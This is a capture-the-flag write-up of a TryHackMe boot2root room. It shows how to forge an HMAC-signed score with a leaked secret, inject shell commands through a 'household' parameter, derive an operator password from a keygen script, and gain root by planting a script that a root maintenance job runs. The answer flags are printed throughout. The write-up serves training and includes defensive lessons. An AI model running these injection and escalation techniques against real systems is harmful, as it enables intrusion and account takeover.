# TryHackMe SQ1: The Unwinnable Game — Sidequest 1 Walkthrough (Advent of Cyber 2026)

**Platform:** TryHackMe  
**Event:** Advent of Cyber 2026 — Sidequests  
**Room:** SQ1: The Unwinnable Game  
**Location:** Cypher Creek  
**Category:** Boot2Root  
**Difficulty:** Easy  
**Flags:** 5/5 — Completed  
**Room:** https://tryhackme.com/room/sq1-the-unwinnable-game-se4d

## Overview

This write-up documents my completion of **SQ1: The Unwinnable Game**, the first Sidequest in TryHackMe Advent of Cyber 2026.

The challenge takes place in Cypher Creek, where a mysterious ransom portal challenges visitors to win an apparently unwinnable browser game. The objective is to investigate the application, gain access to the underlying Linux machine, move between user accounts, and identify the person operating the relay.

The room demonstrates how several security weaknesses can combine into a complete system compromise.

### Topics Covered

- Network reconnaissance with Nmap
- Web application enumeration
- Client-side security weaknesses
- JavaScript source-code inspection
- HMAC-SHA256 signature generation
- OS command injection
- Linux user and filesystem enumeration
- Credential discovery through source-code analysis
- Linux privilege escalation
- Insecure root-level automation

## 1. Reconnaissance and Service Enumeration

After deploying the TryHackMe target machine, I scanned the assigned target IP to identify exposed services.

Replace `<TARGET_IP>` with the IP address displayed by your active room.

```bash
nmap -sC -sV -oN nmap.txt <TARGET_IP>
```

The published room walkthrough identifies these services:

| Port | Service | Description |
|---|---|---|
| 22/tcp | SSH | OpenSSH |
| 31337/tcp | HTTP | Werkzeug / Python web application |

The web application was accessible at:

```text
http://<TARGET_IP>:31337/
```

The website displayed the Cypher Creek Ransom Portal and a browser-based game involving a Yeti.

Rather than relying on the game itself, I inspected the application resources to understand how the score was calculated and validated.

## 2. Client-Side Score Manipulation — Flag 1

### Inspecting the JavaScript

I opened the browser Developer Tools and inspected the JavaScript files loaded by the application.

The important file was:

```text
/static/game.js
```

The source code exposed a hardcoded secret:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

The application used this value to generate an HMAC-SHA256 signature for the submitted score.

This was a serious security weakness. Any secret delivered to a browser can be inspected by the user.

### Understanding HMAC-SHA256

HMAC (Hash-based Message Authentication Code) uses a secret key to authenticate data.

In this challenge, the browser generated a signature for the score. Because the secret was exposed in client-side JavaScript, it was possible to generate a valid signature independently.

The following Python example generates a signature for a score of 100:

```python
import hmac
import hashlib

secret = b"yeti-loves-round-numbers"
score = 100

signature = hmac.new(
    secret,
    str(score).encode(),
    hashlib.sha256
).hexdigest()

print(signature)
```

The resulting signature can be submitted to the room's score endpoint:

```text
POST /api/score
```

Example request structure:

```json
{
  "score": 100,
  "sig": "<GENERATED_SIGNATURE>"
}
```

After the server accepted the forged score, the game marked the challenge as won.

### Accessing the Vault

The vault was available at:

```text
http://<TARGET_IP>:31337/vault
```

The first flag was displayed on the page.

**Flag 1 — Claim the prize the game always promised**

```text
THM{never_trust_a_client_side_scoreboard}
```

**Security lesson:** Never expose cryptographic secrets or rely on client-side validation for security-critical decisions. Validation must be performed securely on the server.

## 3. OS Command Injection — Initial Access

After accessing the vault, I inspected another JavaScript file:

```text
/static/vault.js
```

The application sent a user-controlled `household` parameter to:

```text
POST /api/recover
```

This endpoint handled file recovery requests.

### Testing the Input

A normal household value could be tested first:

```text
creekside_inn
```

The next step was to determine whether the application safely handled special shell characters.

A command-injection test using `id`:

```text
creekside_inn; id
```

The response disclosed the executing account:

```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

This confirmed OS command execution as the `relay` user.

### Understanding the Root Cause

The application source contained unsafe shell execution. User-controlled input was concatenated into a command and passed to `subprocess.check_output()` with:

```python
shell=True
```

This allowed shell metacharacters in the input to execute additional commands.

The vulnerability provided the first foothold on the Linux machine.

**Security lesson:** Avoid passing untrusted input into shell commands. Use argument lists with `shell=False`, validate input, and apply least privilege.

## 4. Relay User Enumeration — Flag 2

After obtaining command execution as `relay`, I inspected the account's home directory.

```bash
ls -la /home/relay
```

The directory contained files and application-related resources, including:

```text
.bash_history
relay-app
user.txt
venv
```

The user flag was stored in:

```bash
cat /home/relay/user.txt
```

**Flag 2 — Your first foothold on the machine**

```text
THM{the_stream_gives_up_its_files}
```

### Investigating Bash History

I also inspected the relay user's command history:

```bash
cat /home/relay/.bash_history
```

Two interesting commands appeared:

```text
python3 keygen.py
su operator
```

These entries suggested that the relay account had previously generated a credential and switched to another local account named `operator`.

This provided a useful lead for further enumeration.

## 5. Investigating /opt/cypher-stream — Flag 3

The next investigation focused on:

```bash
ls -la /opt/cypher-stream
```

The directory contained several interesting files:

| File | Investigation purpose |
|---|---|
| `flag_enum.txt` | Enumeration note |
| `keygen.py` | Credential-generation script |
| `recover.sh` | Recovery script |
| `relay-maintenance-runner.py` | Maintenance process |
| `queue/` | Application queue directory |

I inspected the enumeration note:

```bash
cat /opt/cypher-stream/flag_enum.txt
```

It revealed the third flag.

**Flag 3 — The relay left notes to itself**

```text
THM{the_key_was_hiding_in_the_comments}
```

This finding demonstrated why configuration files, application directories, scripts, and comments should be included in host enumeration.

## 6. Credential Discovery — Relay to Operator

The command history indicated that the `keygen.py` script was used to generate an operator credential.

I inspected the script:

```bash
cat /opt/cypher-stream/keygen.py
```

The script used the machine hostname and a hardcoded salt:

```text
ransommit-cypher-2026
```

The password-generation process was based on:

1. Reading the system hostname.
2. Combining it with the hardcoded salt.
3. Calculating a SHA-256 digest.
4. Taking the first 16 hexadecimal characters.

### Generating the Credential

First, identify the hostname:

```bash
hostname
```

Then execute the provided script:

```bash
python3 /opt/cypher-stream/keygen.py
```

The script generates the operator credential for the current machine.

### Switching to the Operator Account

The discovered credential can be used for local account switching:

```bash
su operator
```

Enter the generated password when prompted.

Verify the account:

```bash
whoami
id
```

The expected account is:

```text
operator
```

### Retrieving the Fourth Flag

Inspect the operator's home directory:

```bash
ls -la /home/operator
```

Read the flag:

```bash
cat /home/operator/operator.txt
```

**Flag 4 — The same recipe, every time**

```text
THM{same_recipe_every_time}
```

**Security lesson:** Predictable credential-generation mechanisms and hardcoded secrets can expose accounts. Credentials should be generated using secure, unpredictable mechanisms and protected appropriately.

## 7. Privilege Escalation — Operator to Root

The final investigation focused on the maintenance process.

The relevant script was:

```text
/opt/cypher-stream/relay-maintenance-runner.py
```

I inspected it:

```bash
cat /opt/cypher-stream/relay-maintenance-runner.py
```

The script monitored this directory:

```text
/home/operator/maintenance
```

The important behavior was that the maintenance runner executed eligible operator-owned files using:

```python
subprocess.run(["/bin/bash", path], timeout=10)
```

The process was running with root privileges.

### Confirming the Running Process

```bash
ps aux | grep relay-maintenance
```

The process output showed the Python maintenance runner running as `root`.

### Understanding the Privilege Escalation

The problem was the trust relationship between the maintenance directory and the privileged process:

- The `operator` account could create files in the monitored directory.
- The maintenance runner executed eligible files as root.
- The runner did not safely isolate the execution of operator-controlled scripts.

This created a privilege-escalation path from `operator` to `root`.

### Retrieving the Root Flag

Within the authorized TryHackMe lab, an operator-owned maintenance script can be created to copy the root flag to a readable temporary file:

```bash
printf '%s\n' \
'#!/bin/bash' \
'cat /root/root.txt > /tmp/rootflag' \
'chmod 644 /tmp/rootflag' \
> /home/operator/maintenance/rootjob.sh
```

Allow the maintenance runner time to process the task, then read the resulting file:

```bash
cat /tmp/rootflag
```

**Flag 5 — Who really runs the relay**

```text
THM{the_yeti_trusted_too_soon}
```

The final flag confirmed successful completion of the five-stage challenge.

**Security lesson:** A privileged automation process must never blindly execute scripts controlled by a less-privileged account. Validate ownership, permissions, execution paths, and task authorization. Prefer narrowly scoped, explicitly authorized operations.

## 8. Complete Attack Chain

The exploitation path can be summarized as follows:

```text
Cypher Creek Ransom Portal
          |
          v
Inspect game.js
          |
          v
Discover exposed HMAC secret
          |
          v
Forge score signature
          |
          v
Access the vault
          |
          v
Exploit /api/recover
          |
          v
Command execution as relay
          |
          v
Inspect Linux files and scripts
          |
          v
Discover keygen.py
          |
          v
Switch to operator
          |
          v
Inspect maintenance runner
          |
          v
Exploit root-level automation
          |
          v
Root access
```

## 9. All Five Flags — Completion Summary

| Question | Flag | Status |
|---|---|---|
| Claim the prize the game always promised | `THM{never_trust_a_client_side_scoreboard}` | Completed |
| Your first foothold on the machine | `THM{the_stream_gives_up_its_files}` | Completed |
| The relay left notes to itself | `THM{the_key_was_hiding_in_the_comments}` | Completed |
| The same recipe, every time | `THM{same_recipe_every_time}` | Completed |
| Who really runs the relay | `THM{the_yeti_trusted_too_soon}` | Completed |

**Room completion: 5/5 flags — 100%.**

## 10. Security Lessons and Defensive Recommendations

| Vulnerability | Recommended mitigation |
|---|---|
| Exposed client-side secret | Keep secrets on the server and protect signing keys |
| Client-side score validation | Perform authoritative validation server-side |
| OS command injection | Avoid shell execution and use safe argument handling |
| Predictable credential generation | Use cryptographically secure random credentials |
| Sensitive information in scripts and history | Restrict file access and avoid storing secrets in shell history |
| Root execution of operator-controlled scripts | Remove untrusted write access and use least-privilege automation |

### Blue Team and SOC Analyst Relevance

This room also demonstrates useful investigation opportunities for a SOC analyst:

- Monitor unusual web application input and command execution.
- Investigate web-server processes spawning shells or unexpected child processes.
- Review authentication and account-switching activity.
- Monitor access to sensitive files and credential-generation scripts.
- Detect privileged processes executing scripts from user-writable directories.
- Correlate web requests, process creation, and Linux authentication logs.

These behaviors can provide useful detection opportunities during Linux host investigations.

## 11. Key Takeaways

- Browser-delivered JavaScript can be inspected by users.
- Client-side secrets cannot provide reliable authentication.
- HMAC signatures must be generated and validated securely.
- Unsafe shell execution can expose a server to command injection.
- Linux command history and application directories can reveal investigation leads.
- Predictable credential-generation algorithms create account security risks.
- Privileged automation must not execute untrusted user-controlled files.
- Least privilege is essential for Linux services and scheduled tasks.

## 12. Conclusion

SQ1: The Unwinnable Game was a practical introduction to the Sidequests 2026 series.

What initially appeared to be a browser-based game became a multi-stage Linux security investigation involving web application weaknesses, command injection, credential discovery, and privilege escalation.

The main lesson is that individually small security mistakes can combine into a complete system compromise.

## References

- [Official TryHackMe Room — SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)
- [Technical Walkthrough Reference — TryHackMe SQ1](https://medium.com/@jisantarif55/tryhackme-sq1-the-unwinnable-game-complete-walkthrough-aoc-sidequests-2026-ce4a0c5014dd)

---

**Author:** Hamza Malik  
**GitHub:** [hamzamalik97](https://github.com/hamzamalik97)  
**Learning Focus:** SOC Analyst | Blue Team | Linux Security | Security Monitoring

*This documentation is for educational purposes and covers activity within the authorized TryHackMe lab environment.*
